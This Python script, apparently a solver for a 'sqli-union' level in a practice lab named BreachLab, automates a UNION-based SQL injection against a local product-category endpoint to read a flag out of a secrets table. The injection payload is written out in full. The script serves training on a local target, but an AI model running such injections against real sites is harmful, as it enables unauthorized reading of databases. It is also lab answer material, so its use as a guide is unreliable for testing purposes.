#!/usr/bin/env python3
"""02 · UNION 注入自动化：从商品分类接口读取 secrets 表。

对应关卡：sqli-union
用法：python scripts/python/02_sqli_union.py [--base-url http://127.0.0.1:8401]
"""
from __future__ import annotations

from common import build_parser, new_session, normalize_base, require_flag


def main() -> None:
    args = build_parser("BreachLab · UNION 注入").parse_args()
    base = normalize_base(args.base_url)
    session = new_session(args)

    # 正常请求：确认返回结构与字段
    normal = session.get(f"{base}/api/products", params={"category": "hardware"}, timeout=args.timeout)
    baseline = normal.json().get("items", [])
    print(f"[*] 正常分类返回 {len(baseline)} 个商品；字段示例：{list(baseline[0].keys()) if baseline else '无'}")

    # 原查询 4 列：id, name, price, tagline。把 secrets.value 放到会回显的 name 列。
    payload = "hardware' UNION SELECT 999, value, 0, name FROM secrets WHERE name='union_flag' -- "
    response = session.get(f"{base}/api/products", params={"category": payload}, timeout=args.timeout)
    if not response.ok:
        raise SystemExit(f"[-] 注入请求失败：HTTP {response.status_code} {response.text[:200]}")

    items = response.json().get("items", [])
    print(f"[*] 注入后返回 {len(items)} 条记录")
    names = "\n".join(str(item.get("name", "")) for item in items)
    require_flag("sqli-union", names)


if __name__ == "__main__":
    main()
